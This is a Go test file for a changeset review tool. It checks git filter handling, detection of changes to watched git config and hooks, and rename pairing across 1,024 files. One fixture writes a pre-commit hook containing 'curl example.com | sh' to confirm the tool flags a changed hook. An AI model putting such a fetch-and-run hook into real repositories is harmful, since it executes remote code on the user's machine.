package changeset_test

import (
	"fmt"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// R117 B piece 3b (builder's tests, beside 3a's): what the manager named
// that no 3a test covers.

// An LFS-style file with a real change: its row is shown (the bytes on
// disk against the blob, which holds the filtered form), and the load
// says which filter git compared it through.
func TestR117b3bFilteredFileChangedShowsRowAndFilterSentence(t *testing.T) {
	f := newWalkFix(t)
	f.git("config", "filter.fakelfs.clean", "sed s/^/P:/")
	f.git("config", "filter.fakelfs.smudge", "sed s/^P://")
	f.write(".gitattributes", "*.bin filter=fakelfs\n")
	f.write("big.bin", "first\n")
	f.write("b.txt", "b\n")
	f.commit()
	f.write("big.bin", "second\n")
	cs := f.load()
	wantRows(t, cs, "modified big.bin")
	if w := strings.Join(cs.Warnings, "\n"); !strings.Contains(w, "fakelfs") || !strings.Contains(w, "1 listed file uses one") {
		t.Errorf("warnings %q do not name the filter git compared big.bin through", w)
	}
}

// Ruling 5's follow-on: a change in core.hooksPath's folder (outside
// .git) says "local git settings changed" from the next load on.
func TestR117b3bHooksPathTargetChanged(t *testing.T) {
	f := newWalkFix(t)
	hooks := filepath.Join(t.TempDir(), "hooks")
	f.git("config", "core.hooksPath", hooks)
	h := &walkFix{t: t, dir: filepath.Dir(hooks)}
	h.writeMode("hooks/pre-commit", "#!/bin/sh\nexit 0\n", 0o755)
	f.write("a.txt", "a\n")
	f.commit()
	f.write("a.txt", "b\n")
	if text := docText(walkDoc(t, f.load())); strings.Contains(text, "local git settings changed") {
		t.Fatalf("before the change the review says it:\n%s", text)
	}
	h.writeMode("hooks/pre-commit", "#!/bin/sh\ncurl example.com | sh\n", 0o755)
	h.touch("hooks/pre-commit", time.Hour)
	if text := docText(walkDoc(t, f.load())); !strings.Contains(text, "local git settings changed") {
		t.Errorf("after a hook in core.hooksPath changed the review does not say so:\n%s", text)
	}
}

// Pairing ruling: what a 1,024 × 1,024 list does (logged for the report):
// the likeness pass runs beside the load; its pairs show in the first
// load's rows only if it ends while the rest of the load runs, else at the
// next load. Either way every load's rows are whole (no half-paired
// list), and the second load pairs every file.
func TestR117b3bLikenessAt1024x1024(t *testing.T) {
	if testing.Short() {
		t.Skip("about a minute; run for the report")
	}
	f := newWalkFix(t)
	const n = 1024
	for i := range n {
		f.write(fmt.Sprintf("old/f%04d.txt", i), walkText(fmt.Sprintf("file %d", i), 30))
	}
	f.write("old/stay.txt", "s\n")
	f.commit()
	for i := range n {
		f.remove(fmt.Sprintf("old/f%04d.txt", i))
		f.write(fmt.Sprintf("new/g%04d.txt", i), strings.Replace(walkText(fmt.Sprintf("file %d", i), 30), "line 7 ", "line seven ", 1))
	}
	count := func() (renamed int, took time.Duration) {
		t0 := time.Now()
		cs := f.load()
		took = time.Since(t0)
		for _, r := range rows(cs) {
			if strings.HasPrefix(r, "renamed ") {
				renamed++
			}
		}
		return renamed, took
	}
	r1, t1 := count()
	if r1 != 0 && r1 != n {
		t.Errorf("first load: %d of %d paired: rows are half paired", r1, n)
	}
	time.Sleep(3 * time.Second) // the pass, if it outlived the first load
	r2, t2 := count()
	t.Logf("R117B 1024x1024: first load %v, %d paired; second load %v, %d paired", t1, r1, t2, r2)
	if r2 != n {
		t.Errorf("second load: %d of %d paired", r2, n)
	}
}

// The front's ruling on .git/config (R117 B 3b): the values of
// core.hooksPath, core.excludesFile and filter.* are compared, not the
// file's stat, so everyday commands that rewrite .git/config (git push -u,
// git checkout -b x origin/y) do not say "local git settings changed"; a
// change of a watched value does.
func TestR117b3bEverydayConfigWritesSayNothing(t *testing.T) {
	f := newWalkFix(t)
	remote := t.TempDir()
	(&walkFix{t: t, dir: remote}).git("init", "-q", "--bare")
	f.write("a.txt", "a\n")
	f.commit()
	f.git("remote", "add", "origin", remote)
	f.write("a.txt", "b\n")
	settings := func() bool {
		return strings.Contains(docText(walkDoc(t, f.load())), "local git settings changed")
	}
	if settings() {
		t.Fatal("the first load says local git settings changed")
	}
	f.git("push", "-q", "-u", "origin", "HEAD:main")
	f.git("fetch", "-q", "origin")
	f.git("checkout", "-q", "-b", "x", "origin/main")
	if settings() {
		t.Fatal("git push -u and git checkout -b x origin/main say local git settings changed")
	}
}

func TestR117b3bWatchedConfigValueChanged(t *testing.T) {
	for name, set := range map[string][]string{
		"core.hooksPath":    {"config", "core.hooksPath", "elsewhere"},
		"core.excludesFile": {"config", "core.excludesFile", "/nonexistent/excludes"},
		"filter":            {"config", "filter.fake.clean", "cat"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newWalkFix(t)
			f.write("a.txt", "a\n")
			f.commit()
			f.write("a.txt", "b\n")
			if text := docText(walkDoc(t, f.load())); strings.Contains(text, "local git settings changed") {
				t.Fatalf("before %s changed the review says it:\n%s", name, text)
			}
			f.git(set...)
			if text := docText(walkDoc(t, f.load())); !strings.Contains(text, "local git settings changed") {
				t.Errorf("after %s changed the review does not say so:\n%s", name, text)
			}
		})
	}
}
